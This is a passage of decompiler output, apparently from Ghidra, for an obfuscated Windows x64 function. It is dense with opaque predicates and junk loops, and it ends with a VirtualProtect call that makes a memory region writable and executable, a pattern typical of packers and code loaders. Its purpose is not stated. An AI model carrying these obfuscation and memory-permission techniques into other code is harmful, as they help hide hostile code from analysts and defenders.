        uVar30 = local_4c ^ 0x97134b37;
        if (!(bool)((bVar38 | uVar15 + 0x13099b1d + (uVar15 ^ uVar15 + 0x13099b1d) * 0x13099b1d ==
                              uVar16 + 0x13099b1e + (uVar16 ^ uVar16 + 0x13099b1d) * 0x13099b1d) &
                   (bVar38 | uVar20 + 0x46ffd0f4 + (uVar20 ^ uVar20 + 0x46ffd0f4) * 0x46ffd0f5 ==
                             uVar30 + 0x46ffd0f4 + (uVar30 ^ uVar30 + 0x46ffd0f4) * 0x46ffd0f5))) {
          *(undefined8 *)(puVar26 + -8) = 0x140058cbc;
          lVar9 = FUN_1400a69b0();
          lVar9 = -lVar9;
          puVar17 = (uint *)(puVar26 + lVar9);
          *(undefined8 *)(puVar26 + lVar9 + -8) = 0x140058ccc;
          lVar10 = FUN_1400a69b0();
          lVar10 = -lVar10;
          pdVar21 = (double *)(puVar26 + lVar10 + lVar9);
          *(undefined8 *)(puVar26 + lVar10 + lVar9 + -8) = 0x140058cdc;
          lVar11 = FUN_1400a69b0();
          lVar11 = -lVar11;
          *puVar17 = 0xa082e17e;
          uVar15 = (*puVar17 ^ 0x1202b681) * -0x61c8864f;
          uVar15 = uVar15 ^ uVar15 >> 7;
          *pdVar21 = (double)(int)uVar15;
          *puVar17 = (uint)(longlong)*pdVar21;
          puVar26[lVar11 + lVar10 + lVar9] = 0x17;
          puVar26[lVar11 + lVar10 + lVar9 + 1] = 0x35;
          puVar26[lVar11 + lVar10 + lVar9 + 2] = 0x5e;
          puVar26[lVar11 + lVar10 + lVar9 + 3] = 0xc;
          uVar35 = CONCAT44(uVar15,uVar15);
          *(undefined8 *)(puVar26 + lVar11 + lVar10 + lVar9 + -8) = 0x140058d36;
          lVar12 = FUN_1400a69b0();
          puVar27 = (undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9);
          *(undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
        }
        uVar15 = 0;
        do {
          uVar15 = uVar15 + 1;
        } while (uVar15 < ((uint)&local_45 & 3) + 1);
      }
      uVar15 = local_44 ^ (uint)&local_45 ^ 0x472aefde;
      uVar16 = uVar15 + 0xa4ed991e;
      uStack_cc = (uVar16 + (uVar15 ^ uVar16) * -0x5b1266e1 >> 0x17 & 1) == 0;
      if (!(bool)uStack_cc) {
        uVar15 = 0;
        do {
          uVar15 = uVar15 + 1;
        } while (uVar15 < ((uint)&local_45 & 3) + 1);
        uStack_d0 = 0;
      }
      local_64 = (int)&local_64 + 0xf744776b;
    }
    else {
      uStack_d4 = (((local_44 ^ (uint)&local_45) + 0xab2531d6 ^ 0xca8104eb) * 0x21a9e800 >> 0x1e & 1
                  ) == 0;
      if (!(bool)uStack_d4) {
        uVar15 = 0;
        do {
          uVar15 = uVar15 + 1;
        } while (uVar15 < ((uint)&local_45 & 3) + 1);
        uVar15 = local_58[2] + 0xbf009a37 ^ 0x4044471c;
        uVar16 = local_58[2] + 0xbf009a37 ^ 0x4044471c;
        uStack_d8 = 0;
        if ((uVar15 * 0x26e95800 | uVar15 * -0xbb22d5 >> 0x15) !=
            (uVar16 * 0x26e95800 | uVar16 * -0xbb22d5 >> 0x15)) {
          puStack_2e8 = &LAB_14005900e;
        }
      }
      uStack_dc = ((local_44 ^ (uint)&local_45 ^ 0xe10ca462) * 0x5db31d80 >> 0x17 & 1) == 0;
      if (!(bool)uStack_dc) {
        uVar15 = 0;
        do {
          uVar15 = uVar15 + 1;
        } while (uVar15 < ((uint)&local_45 & 3) + 1);
        uStack_e0 = 0;
      }
      uStack_232 = 0xc0;
      uStack_234 = 0x3148;
      puStack_370 = &LAB_140059126;
      uStack_e4 = -1 < (int)(((local_44 ^ (uint)&local_45) + 0x81629428 ^ 0x58ee2164) * -0x26734ab3)
      ;
      if (!(bool)uStack_e4) {
        uVar15 = 0;
        do {
          uVar15 = uVar15 + 1;
        } while (uVar15 < ((uint)&local_45 & 3) + 1);
        uVar16 = (local_58[2] ^ 0xceaa892b) + 0x41f319c0;
        uVar15 = (local_58[2] ^ 0xceaa892b) + 0x41f319c0;
        if (uVar16 + (local_58[2] ^ 0xceaa892b ^ uVar16) * 0x41f319c1 !=
            uVar15 + (local_58[2] ^ 0xceaa892b ^ uVar15) * 0x41f319c1) {
          puStack_338 = &LAB_1400592b8;
        }
      }
      local_60 = (int)&local_60 + 0x78a8f81f;
      uVar15 = local_44 ^ (uint)&local_45 ^ 0x78fd6e5d;
      uStack_ec = ((uVar15 * 0x786e5680 ^ uVar15 * 0x52f0dcad >> 0xd) >> 0xd & 1) == 0;
      puVar25 = puVar26;
      if (!(bool)uStack_ec) {
        iVar6 = (uint)&local_45 * 0x9e37;
        uVar16 = iVar6 + 0xa4ca;
        uVar15 = iVar6 + 0x5dc7;
        bVar38 = ((uVar16 ^ (uVar16 & 0xffff) >> 7) * 0xf301 + 0xb2cf & 0xffff) ==
                 ((uVar15 ^ (uVar15 & 0xffff) >> 7) * 0xf301 + 0x84c4 & 0xffff);
        uVar15 = local_4c ^ 0x6e5dbf92;
        uVar16 = local_4c ^ 0x6e5dbf92;
        if ((((local_4c ^ (uint)&local_45) + 0x796466d5 ^ 0x2c3f) * -0x5da8a800 >> 0x11 & 1) == 0) {
          bVar38 = bVar38 && uVar15 + 0xb79eda4a + (uVar15 ^ uVar15 + 0xb79eda4a) * -0x486125b5 ==
                             uVar16 + 0xb79eda4a + (uVar16 ^ uVar16 + 0xb79eda4a) * -0x486125b5;
        }
        uVar15 = local_4c + 0xd08e7019 ^ 0x1f1ab21e;
        uVar16 = local_4c + 0xd08e7019 ^ 0x1f1ab21e;
        uVar20 = local_4c ^ 0x440b60e6;
        uVar30 = local_4c ^ 0x440b60e6;
        if (!(bool)((bVar38 | (uVar15 * -0x59efc800 | uVar15 * -0x306b3df9 >> 0x15) ==
                              (uVar16 * -0x59efc800 | uVar16 * -0x306b3df9 >> 0x15) + 1) &
                   (bVar38 | uVar20 + 0x86e73ee6 + (uVar20 ^ uVar20 + 0x86e73ee6) * -0x7918c119 ==
                             uVar30 + 0x86e73ee6 + (uVar30 ^ uVar30 + 0x86e73ee6) * -0x7918c119))) {
          *(undefined8 *)(puVar26 + -8) = 0x1400594ce;
          lVar9 = FUN_1400a69b0();
          lVar9 = -lVar9;
          puVar17 = (uint *)(puVar26 + lVar9);
          *(undefined8 *)(puVar26 + lVar9 + -8) = 0x1400594de;
          lVar10 = FUN_1400a69b0();
          lVar10 = -lVar10;
          pdVar21 = (double *)(puVar26 + lVar10 + lVar9);
          *(undefined8 *)(puVar26 + lVar10 + lVar9 + -8) = 0x1400594ee;
          lVar11 = FUN_1400a69b0();
          lVar11 = -lVar11;
          *puVar17 = 0x3b46af5e;
          uVar15 = (*puVar17 ^ 0x38fc4c23) * -0x61c8864f;
          uVar15 = uVar15 ^ uVar15 >> 7;
          *pdVar21 = (double)(int)uVar15;
          *puVar17 = (uint)(longlong)*pdVar21;
          puVar26[lVar11 + lVar10 + lVar9] = 0x5a;
          puVar26[lVar11 + lVar10 + lVar9 + 1] = 0x1e;
          puVar26[lVar11 + lVar10 + lVar9 + 2] = 4;
          puVar26[lVar11 + lVar10 + lVar9 + 3] = 0xf;
          uVar35 = CONCAT44(uVar15,uVar15);
          *(undefined8 *)(puVar26 + lVar11 + lVar10 + lVar9 + -8) = 0x14005954a;
          lVar12 = FUN_1400a69b0();
          puVar25 = puVar26 + -lVar12 + lVar11 + lVar10 + lVar9;
          *(undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
        }
        uVar15 = 0;
        do {
          uVar15 = uVar15 + 1;
        } while (uVar15 < ((uint)&local_45 & 3) + 1);
        uStack_f0 = 0;
      }
      uVar15 = local_44 ^ (uint)&local_45 ^ 0xeedff1fd;
      uVar16 = uVar15 + 0xc9e39715;
      uStack_f4 = (uVar16 + (uVar15 ^ uVar16) * -0x361c68eb >> 4 & 1) == 0;
      if (!(bool)uStack_f4) {
        uVar15 = 0;
        do {
          uVar15 = uVar15 + 1;
        } while (uVar15 < ((uint)&local_45 & 3) + 1);
        uStack_f8 = 0;
      }
      local_5c = (int)&local_5c + 0x6332db2f;
      uVar15 = local_44 ^ (uint)&local_45 ^ 0x76ea3608;
      uStack_fc = ((uVar15 * 0x18bd9a80 ^ uVar15 * -0x55ce84cb >> 0xd) >> 0xf & 1) == 0;
      puVar26 = puVar25;
      pFStack_250 = pFVar8;
      if (!(bool)uStack_fc) {
        uVar15 = local_4c ^ 0x769f5498;
        uVar20 = local_4c ^ 0x769f5498;
        uVar30 = local_4c ^ (uint)&local_45 ^ 0x90e68f8f;
        uVar16 = local_4c ^ 0x9875f14c;
        uVar28 = local_4c ^ 0x9875f14c;
        uVar19 = local_4c + 0x287ae180 ^ 0xa7d1f403;
        uVar29 = local_4c + 0x287ae180 ^ 0xa7d1f403;
        if (((uVar30 + 0xee4e09af + (uVar30 ^ uVar30 + 0xee4e09af) * -0x11b1f651 >> 0x15 & 1) == 0
            && uVar15 + 0x4d21befd + (uVar15 ^ uVar15 + 0x4d21befd) * 0x4d21befd !=
               uVar20 + 0x4d21befd + (uVar20 ^ uVar20 + 0x4d21befd) * 0x4d21befd) &&
            (uVar16 + 0xb5280b9b + (uVar16 ^ uVar16 + 0xb5280b9b) * -0x4ad7f465 !=
             uVar28 + 0xb5280b9c + (uVar28 ^ uVar28 + 0xb5280b9b) * -0x4ad7f465 ||
            (uVar19 * 0x58ac1800 | uVar19 * -0x7054ea7d >> 0x15) !=
            (uVar29 * 0x58ac1800 | uVar29 * -0x7054ea7d >> 0x15))) {
          *(undefined8 *)(puVar25 + -8) = 0x14005992d;
          lVar9 = FUN_1400a69b0();
          lVar9 = -lVar9;
          puVar17 = (uint *)(puVar25 + lVar9);
          *(undefined8 *)(puVar25 + lVar9 + -8) = 0x14005993d;
          lVar10 = FUN_1400a69b0();
          lVar10 = -lVar10;
          pdVar21 = (double *)(puVar25 + lVar10 + lVar9);
          *(undefined8 *)(puVar25 + lVar10 + lVar9 + -8) = 0x14005994d;
          lVar11 = FUN_1400a69b0();
          lVar11 = -lVar11;
          *puVar17 = 0x965865d0;
          uVar15 = (*puVar17 ^ 0xb1b885c6) * -0x61c8864f;
          uVar15 = uVar15 ^ uVar15 >> 7;
          *pdVar21 = (double)(int)uVar15;
          *puVar17 = (uint)(longlong)*pdVar21;
          puVar25[lVar11 + lVar10 + lVar9] = 0x2d;
          puVar25[lVar11 + lVar10 + lVar9 + 1] = 0x1e;
          puVar25[lVar11 + lVar10 + lVar9 + 2] = 0x47;
          puVar25[lVar11 + lVar10 + lVar9 + 3] = 2;
          uVar35 = CONCAT44(uVar15,uVar15);
          *(undefined8 *)(puVar25 + lVar11 + lVar10 + lVar9 + -8) = 0x1400599a7;
          lVar12 = FUN_1400a69b0();
          puVar26 = puVar25 + -lVar12 + lVar11 + lVar10 + lVar9;
          *(undefined8 *)(puVar25 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
        }
        uVar15 = 0;
        do {
          uVar15 = uVar15 + 1;
        } while (uVar15 < ((uint)&local_45 & 3) + 1);
        uStack_100 = 0;
      }
      uStack_104 = ((local_44 ^ (uint)&local_45 ^ 0xdfc2ef50) * 0x6c150f80 >> 0x1a & 1) == 0;
      if (!(bool)uStack_104) {
        puStack_378 = &LAB_140059ae6;
        uVar15 = 0;
        do {
          uVar15 = uVar15 + 1;
        } while (uVar15 < ((uint)&local_45 & 3) + 1);
        uStack_108 = 0;
      }
      local_58[0] = (int)local_58 + 0x6bfb78b3;
      DStack_23c = 0;
      uStack_10c = ((local_44 ^ (uint)&local_45 ^ 0x6b1759cf) * 0x9949580 >> 0x18 & 1) == 0;
      if (!(bool)uStack_10c) {
        uVar15 = 0;
        do {
          uVar15 = uVar15 + 1;
        } while (uVar15 < ((uint)&local_45 & 3) + 1);
        puStack_2c0 = &LAB_140059c70;
        uStack_110 = 0;
      }
      uVar15 = local_4c + 0x3270baf7 ^ 0xf6b488b;
      uVar16 = local_4c + 0x3270baf7 ^ 0xf6b488b;
      bVar38 = (uVar15 * -0x206c1800 | uVar15 * 0x3d1bf27d >> 0x15) ==
               (uVar16 * -0x206c1800 | uVar16 * 0x3d1bf27d >> 0x15);
      uVar15 = local_4c ^ 0x991fc04c;
      uVar16 = local_4c ^ 0x991fc04c;
      if ((((local_4c ^ (uint)&local_45) + 0xf0e173f1 ^ 0xaf4a80b) * -0x5ea2405 & 0x80000000) == 0)
      {
        bVar38 = bVar38 && uVar15 + 0x3692a3f4 + (uVar15 ^ uVar15 + 0x3692a3f4) * 0x3692a3f5 ==
                           uVar16 + 0x3692a3f4 + (uVar16 ^ uVar16 + 0x3692a3f4) * 0x3692a3f5;
      }
      uVar15 = local_4c ^ 0xc3906341;
      uVar16 = local_4c ^ 0xc3906341;
      puVar25 = puVar26;
      if (!(bool)((bVar38 | ((local_4c ^ 0x23bdb91e) * 0x27d6d080 ^
                            (local_4c ^ 0x23bdb91e) * 0x6a4fada1 >> 0xd) ==
                            ((local_4c ^ 0x23bdb91e) * 0x27d6d080 ^
                            (local_4c ^ 0x23bdb91e) * 0x6a4fada1 >> 0xd) + 1) &
                 (bVar38 | uVar15 + 0x5dfac3e1 + (uVar15 ^ uVar15 + 0x5dfac3e1) * 0x5dfac3e1 ==
                           uVar16 + 0x5dfac3e1 + (uVar16 ^ uVar16 + 0x5dfac3e1) * 0x5dfac3e1))) {
        *(undefined8 *)(puVar26 + -8) = 0x140059dfb;
        lVar9 = FUN_1400a69b0();
        lVar9 = -lVar9;
        puVar17 = (uint *)(puVar26 + lVar9);
        *(undefined8 *)(puVar26 + lVar9 + -8) = 0x140059e0b;
        lVar10 = FUN_1400a69b0();
        lVar10 = -lVar10;
        pdVar21 = (double *)(puVar26 + lVar10 + lVar9);
        *(undefined8 *)(puVar26 + lVar10 + lVar9 + -8) = 0x140059e1b;
        lVar11 = FUN_1400a69b0();
        lVar11 = -lVar11;
        *puVar17 = 0x26e94182;
        uVar15 = (*puVar17 ^ 0xe8bddb4f) * -0x61c8864f;
        uVar15 = uVar15 ^ uVar15 >> 7;
        *pdVar21 = (double)(int)uVar15;
        *puVar17 = (uint)(longlong)*pdVar21;
        puVar26[lVar11 + lVar10 + lVar9] = 0x46;
        puVar26[lVar11 + lVar10 + lVar9 + 1] = 0x6b;
        puVar26[lVar11 + lVar10 + lVar9 + 2] = 0x44;
        puVar26[lVar11 + lVar10 + lVar9 + 3] = 0x7f;
        uVar35 = CONCAT44(uVar15,uVar15);
        *(undefined8 *)(puVar26 + lVar11 + lVar10 + lVar9 + -8) = 0x140059e75;
        lVar12 = FUN_1400a69b0();
        puVar25 = puVar26 + -lVar12 + lVar11 + lVar10 + lVar9;
        *(undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
      }
      local_60 = (int)&local_60 + 0x363d19f5;
      SStack_248 = 3;
      uVar20 = (uint)&local_45;
      uVar15 = (local_4c ^ uVar20) + 0xa57a052c ^ 0xd7f1e1a4;
      uVar30 = DAT_1400c3820 + (uVar15 * 0x5f244800 | uVar15 * 0x728be489 >> 0x15);
      uVar33 = ((ulonglong)&local_45 & 0xffffffff) * 9;
      uVar32 = (ulonglong)local_4c * 5;
      uVar34 = (ulonglong)DAT_1400c3820 * 0xd;
      uVar18 = uVar33 + uVar32 + uVar34;
      uVar31 = uVar33 % 0x1fd + uVar32 % 0x1fd + uVar34 % 0x1fd;
      auVar2._8_8_ = 0;
      auVar2._0_8_ = uVar31;
      bVar38 = uVar18 % 0xfb == (uVar33 % 0xfb + uVar32 % 0xfb + uVar34 % 0xfb) % 0xfb &&
               (((int)uVar18 + (int)(uVar18 / 0x1fd) * -0x1fd ^
                (int)uVar31 + SUB164(auVar2 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd) & 0xffffU) == 0
      ;
      uVar15 = local_4c ^ 0x93fb055b;
      uVar16 = local_4c ^ 0x93fb055b;
      if ((((local_4c ^ uVar20) + 0xa32d4bd4 ^ 0x19ff4) * 0x6a10800 >> 0x10 & 1) == 0) {
        bVar38 = bVar38 && uVar15 + 0xfb3dfe0d + (uVar15 ^ uVar15 + 0xfb3dfe0d) * -0x4c201f3 ==
                           uVar16 + 0xfb3dfe0d + (uVar16 ^ uVar16 + 0xfb3dfe0d) * -0x4c201f3;
      }
      uVar15 = local_4c + 0xd83cf336 ^ 0x96da11cc;
      uVar16 = local_4c + 0xd83cf336 ^ 0x96da11cc;
      uVar20 = local_4c ^ 0xbd8a77a2;
      uVar28 = local_4c ^ 0xbd8a77a2;
      puVar26 = puVar25;
      DAT_1400c3820 = uVar30;
      if (!(bool)((bVar38 | (uVar15 * 0x3717d800 | uVar15 * 0x4ee6e2fb >> 0x15) ==
                            (uVar16 * 0x3717d800 | uVar16 * 0x4ee6e2fb >> 0x15) + 1) &
                 (bVar38 | uVar20 + 0xf8c12bcb + (uVar20 ^ uVar20 + 0xf8c12bcb) * -0x73ed435 ==
                           uVar28 + 0xf8c12bcb + (uVar28 ^ uVar28 + 0xf8c12bcb) * -0x73ed435))) {
        *(undefined8 *)(puVar25 + -8) = 0x14005a13f;
        lVar9 = FUN_1400a69b0();
        lVar9 = -lVar9;
        puVar17 = (uint *)(puVar25 + lVar9);
        *(undefined8 *)(puVar25 + lVar9 + -8) = 0x14005a14f;
        lVar10 = FUN_1400a69b0();
        lVar10 = -lVar10;
        pdVar21 = (double *)(puVar25 + lVar10 + lVar9);
        *(undefined8 *)(puVar25 + lVar10 + lVar9 + -8) = 0x14005a15f;
        lVar11 = FUN_1400a69b0();
        lVar11 = -lVar11;
        *puVar17 = 0x69a96def;
        uVar15 = (*puVar17 ^ 0x5956a5d6) * -0x61c8864f;
        uVar15 = uVar15 ^ uVar15 >> 7;
        *pdVar21 = (double)(int)uVar15;
        *puVar17 = (uint)(longlong)*pdVar21;
        puVar25[lVar11 + lVar10 + lVar9] = 0xc;
        puVar25[lVar11 + lVar10 + lVar9 + 1] = 0x6f;
        puVar25[lVar11 + lVar10 + lVar9 + 2] = 0x45;
        puVar25[lVar11 + lVar10 + lVar9 + 3] = 0x52;
        uVar35 = CONCAT44(uVar15,uVar15);
        *(undefined8 *)(puVar25 + lVar11 + lVar10 + lVar9 + -8) = 0x14005a1b9;
        lVar12 = FUN_1400a69b0();
        puVar26 = puVar25 + -lVar12 + lVar11 + lVar10 + lVar9;
        *(undefined8 *)(puVar25 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
      }
      uVar15 = local_44 ^ (uint)&local_45 ^ 0x2fb9ab9f;
      uVar16 = uVar15 + 0x1283e75a;
      uStack_114 = (uVar16 + (uVar15 ^ uVar16) * 0x1283e75b >> 0x16 & 1) == 0;
      if (!(bool)uStack_114) {
        uVar15 = 0;
        do {
          uVar15 = uVar15 + 1;
        } while (uVar15 < ((uint)&local_45 & 3) + 1);
        uVar16 = (local_58[2] ^ 0x73248ac4) + 0x7760473a;
        uVar15 = (local_58[2] ^ 0x73248ac4) + 0x7760473a;
        if (uVar16 + (local_58[2] ^ 0x73248ac4 ^ uVar16) * 0x7760473b !=
            uVar15 + (local_58[2] ^ 0x73248ac4 ^ uVar15) * 0x7760473b) {
          puStack_2d8 = &LAB_14005a2fb;
        }
      }
      uStack_11c = (((local_44 ^ (uint)&local_45) + 0x1d3aa912 ^ 0xae6dffdc) * -0x45498800 >> 0x12 &
                   1) == 0;
      puVar25 = puVar26;
      if (!(bool)uStack_11c) {
        uVar15 = (uint)&local_45;
        bVar38 = local_4c * local_4c + uVar15 * uVar15 + local_4c * uVar15 * 2 ==
                 (local_4c + uVar15) * (local_4c + uVar15);
        uVar16 = local_4c + 0x37461af7 ^ 0xef0a1e5d;
        uVar20 = local_4c + 0x37461af7 ^ 0xef0a1e5d;
        if ((((local_4c ^ uVar15) + 0x53af8720 ^ 0x179f0c) * -0x3f3e9800 >> 0x15 & 1) == 0) {
          bVar38 = bVar38 && (uVar16 * 0x60255800 | uVar16 * -0x27b3fb55 >> 0x15) ==
                             (uVar20 * 0x60255800 | uVar20 * -0x27b3fb55 >> 0x15);
        }
        if (!(bool)((bVar38 | ((local_4c ^ 0x89d60f15) * -0x6fa12180 ^
                              (local_4c ^ 0x89d60f15) * -0x32df4243 >> 0xd) ==
                              ((local_4c ^ 0x89d60f15) * -0x6fa12180 ^
                              (local_4c ^ 0x89d60f15) * -0x32df4243 >> 0xd) + 1) &
                   (bVar38 | ((local_4c ^ 0xfd7175df) * 0x4c59a180 ^
                             (local_4c ^ 0xfd7175df) * -0x4f674cbd >> 0xd) ==
                             ((local_4c ^ 0xfd7175df) * 0x4c59a180 ^
                             (local_4c ^ 0xfd7175df) * -0x4f674cbd >> 0xd)))) {
          *(undefined8 *)(puVar26 + -8) = 0x14005a4a0;
          lVar9 = FUN_1400a69b0();
          lVar9 = -lVar9;
          puVar17 = (uint *)(puVar26 + lVar9);
          *(undefined8 *)(puVar26 + lVar9 + -8) = 0x14005a4b0;
          lVar10 = FUN_1400a69b0();
          lVar10 = -lVar10;
          pdVar21 = (double *)(puVar26 + lVar10 + lVar9);
          *(undefined8 *)(puVar26 + lVar10 + lVar9 + -8) = 0x14005a4c0;
          lVar11 = FUN_1400a69b0();
          lVar11 = -lVar11;
          *puVar17 = 0x3eb20987;
          uVar15 = (*puVar17 ^ 0xad3c4f65) * -0x61c8864f;
          uVar15 = uVar15 ^ uVar15 >> 7;
          *pdVar21 = (double)(int)uVar15;
          *puVar17 = (uint)(longlong)*pdVar21;
          puVar26[lVar11 + lVar10 + lVar9] = 0x1d;
          puVar26[lVar11 + lVar10 + lVar9 + 1] = 0x23;
          puVar26[lVar11 + lVar10 + lVar9 + 2] = 4;
          puVar26[lVar11 + lVar10 + lVar9 + 3] = 0x7f;
          uVar35 = CONCAT44(uVar15,uVar15);
          *(undefined8 *)(puVar26 + lVar11 + lVar10 + lVar9 + -8) = 0x14005a51a;
          lVar12 = FUN_1400a69b0();
          puVar25 = puVar26 + -lVar12 + lVar11 + lVar10 + lVar9;
          *(undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
        }
        uVar15 = 0;
        do {
          uVar15 = uVar15 + 1;
        } while (uVar15 < ((uint)&local_45 & 3) + 1);
        uStack_120 = 0;
      }
      SVar22 = SStack_248;
      local_64 = (int)&local_64 + 0x7ed207f1;
      uStack_124 = (((local_44 ^ (uint)&local_45) + 0xe181714c ^ 0x3893be88) * -0x6981d800 >> 0x10 &
                   1) == 0;
      puVar27 = (undefined8 *)puVar25;
      if (!(bool)uStack_124) {
        uVar15 = 0;
        do {
          uVar15 = uVar15 + 1;
          uStack_128 = uVar15 < ((uint)&local_45 & 3) + 1;
        } while ((bool)uStack_128);
        uVar15 = local_4c + 0x22b42dd4 ^ 0xf0477115;
        uVar16 = local_4c + 0x22b42dd4 ^ 0xf0477115;
        bVar38 = (uVar15 * -0x6519f800 | uVar15 * -0x2d0ca33f >> 0x15) ==
                 (uVar16 * -0x6519f800 | uVar16 * -0x2d0ca33f >> 0x15);
        uVar15 = local_4c ^ 0x7d353a5f;
        uVar16 = local_4c ^ 0x7d353a5f;
        if ((((local_4c ^ (uint)&local_45) + 0x175124b4 ^ 0x2253) * -0x2fc8c800 >> 0xf & 1) == 0) {
          bVar38 = bVar38 && uVar15 + 0x20e81193 + (uVar15 ^ uVar15 + 0x20e81193) * 0x20e81193 ==
                             uVar16 + 0x20e81193 + (uVar16 ^ uVar16 + 0x20e81193) * 0x20e81193;
        }
        uVar15 = local_4c + 0x5303309d ^ 0x2190b1f6;
        uVar16 = local_4c + 0x5303309d ^ 0x2190b1f6;
        if (!(bool)((bVar38 | ((local_4c ^ 0xa0e31204) * 0x70ebfe80 ^
                              (local_4c ^ 0xa0e31204) * -0x3d1e2803 >> 0xd) ==
                              ((local_4c ^ 0xa0e31204) * 0x70ebfe80 ^
                              (local_4c ^ 0xa0e31204) * -0x3d1e2803 >> 0xd) + 1) &
                   (bVar38 | (uVar15 * -0x63f4a800 | uVar15 * 0x7293816b >> 0x15) ==
                             (uVar16 * -0x63f4a800 | uVar16 * 0x7293816b >> 0x15)))) {
          *(undefined8 *)(puVar25 + -8) = 0x14005a7d9;
          lVar9 = FUN_1400a69b0();
          lVar9 = -lVar9;
          puVar17 = (uint *)(puVar25 + lVar9);
          *(undefined8 *)(puVar25 + lVar9 + -8) = 0x14005a7e9;
          lVar10 = FUN_1400a69b0();
          lVar10 = -lVar10;
          pdVar21 = (double *)(puVar25 + lVar10 + lVar9);
          *(undefined8 *)(puVar25 + lVar10 + lVar9 + -8) = 0x14005a7f9;
          lVar11 = FUN_1400a69b0();
          lVar11 = -lVar11;
          *puVar17 = 0x12467c5d;
          uVar15 = (*puVar17 ^ 0x81fb364a) * -0x61c8864f;
          uVar15 = uVar15 ^ uVar15 >> 7;
          *pdVar21 = (double)(int)uVar15;
          *puVar17 = (uint)(longlong)*pdVar21;
          puVar25[lVar11 + lVar10 + lVar9] = 0x45;
          puVar25[lVar11 + lVar10 + lVar9 + 1] = 0x3b;
          puVar25[lVar11 + lVar10 + lVar9 + 2] = 0x40;
          puVar25[lVar11 + lVar10 + lVar9 + 3] = 0x46;
          uVar35 = CONCAT44(uVar15,uVar15);
          *(undefined8 *)(puVar25 + lVar11 + lVar10 + lVar9 + -8) = 0x14005a855;
          lVar12 = FUN_1400a69b0();
          puVar27 = (undefined8 *)(puVar25 + -lVar12 + lVar11 + lVar10 + lVar9);
          *(undefined8 *)(puVar25 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
        }
      }
      pFVar8 = pFStack_250;
      local_68 = (int)&local_68 + 0xd8d2144f;
      puStack_388 = &LAB_14005a89a;
      if ((((local_44 ^ (uint)&local_45) + 0x8792b21 ^ 0x5e7d7bf2) * 0x22869800 >> 0x11 & 1) != 0) {
        uVar15 = 0;
        do {
          uVar15 = uVar15 + 1;
        } while (uVar15 < ((uint)&local_45 & 3) + 1);
      }
      local_5c = (int)&local_5c + 0x51a46ed;
      pcStack_3a0 = VirtualProtect_exref;
      *(undefined8 *)((longlong)puVar27 + -0x28) = 0x14005a9c9;
      BVar7 = VirtualProtect(pFVar8,SVar22,0x40,&DStack_23c);
      SVar22 = SStack_248;
      puStack_360 = &LAB_14005a9de;
      uStack_134 = (((local_44 ^ (uint)&local_45) + 0x94f698d ^ 0x28fc4ca3) * 0x21b3252f >> 0x18 & 1
                   ) == 0;
      if (!(bool)uStack_134) {
        uVar15 = 0;
        do {
          uVar15 = uVar15 + 1;
        } while (uVar15 < ((uint)&local_45 & 3) + 1);
        uStack_138 = 0;
      }
      local_60 = (int)&local_60 + 0x9db3c661;
      if (BVar7 == 0) {
        uStack_13c = ((local_44 ^ (uint)&local_45 ^ 0xc37a9f16) * 0xb9d82af >> 0x13 & 1) == 0;
        if (!(bool)uStack_13c) {
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
          } while (uVar15 < ((uint)&local_45 & 3) + 1);
          local_358 = &LAB_14005ab9a;
          uStack_140 = 0;
        }
        local_58[0] = (int)local_58 + 0x556026d;
      }
      else {
        uVar15 = local_44 ^ (uint)&local_45 ^ 0xa62f1dda;
        uVar16 = uVar15 + 0x48698aae;
        if ((uVar16 + (uVar15 ^ uVar16) * 0x48698aaf >> 0xb & 1) != 0) {
          uVar16 = (local_58[2] ^ 0xa86756ed) + 0xf99e1b37;
          uVar20 = (local_58[2] ^ 0xa86756ed) + 0xf99e1b37;
          uVar15 = 0;
          if (uVar16 + (local_58[2] ^ 0xa86756ed ^ uVar16) * -0x661e4c9 !=
              uVar20 + (local_58[2] ^ 0xa86756ed ^ uVar20) * -0x661e4c9) {
            puStack_300 = &LAB_14005ac89;
            uVar15 = 0;
          }
          do {
            uVar15 = uVar15 + 1;
          } while (uVar15 < ((uint)&local_45 & 3) + 1);
          uStack_148 = 0;
        }
        uVar15 = local_44 ^ (uint)&local_45 ^ 0x8cfc3916;
        uVar16 = uVar15 + 0x8634ac44;
        uStack_14c = (uVar16 + (uVar15 ^ uVar16) * -0x79cb53bb >> 0x1e & 1) == 0;
        if (!(bool)uStack_14c) {
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
          } while (uVar15 < ((uint)&local_45 & 3) + 1);
          puStack_2a0 = &LAB_14005adb5;
          uStack_150 = 0;
        }
        local_5c = (int)&local_5c + 0xa30c378d;
        uStack_270 = 0;
        uVar16 = (uint)&local_45;
        uVar15 = local_4c ^ uVar16 ^ 0xaa8fdb82;
        uVar20 = local_4c ^ uVar16 ^ 0xaa8fdb82;
        bVar38 = uVar15 + 0xc4549b3f + (uVar15 ^ uVar15 + 0xc4549b3f) * -0x3bab64c1 ==
                 uVar20 + 0xc4549b3f + (uVar20 ^ uVar20 + 0xc4549b3f) * -0x3bab64c1;
        uVar15 = local_4c ^ 0xfbf73aa1;
        uVar20 = local_4c ^ 0xfbf73aa1;
        if ((((local_4c ^ uVar16) + 0xa36048cb ^ 0x2703298e) * -0x7b9c9ebb >> 0x1e & 1) == 0) {
          bVar38 = bVar38 && uVar15 + 0x8dd4fa18 + (uVar15 ^ uVar15 + 0x8dd4fa18) * -0x722b05e7 ==
                             uVar20 + 0x8dd4fa18 + (uVar20 ^ uVar20 + 0x8dd4fa18) * -0x722b05e7;
        }
        uVar15 = local_4c ^ 0xa1db382d;
        uVar16 = local_4c ^ 0xa1db382d;
        puVar26 = (undefined1 *)puVar27;
        if (!(bool)((bVar38 | ((local_4c ^ 0x9ffb5b6e) * 0x6346b780 ^
                              (local_4c ^ 0x9ffb5b6e) * -0x33397291 >> 0xd) ==
                              ((local_4c ^ 0x9ffb5b6e) * 0x6346b780 ^
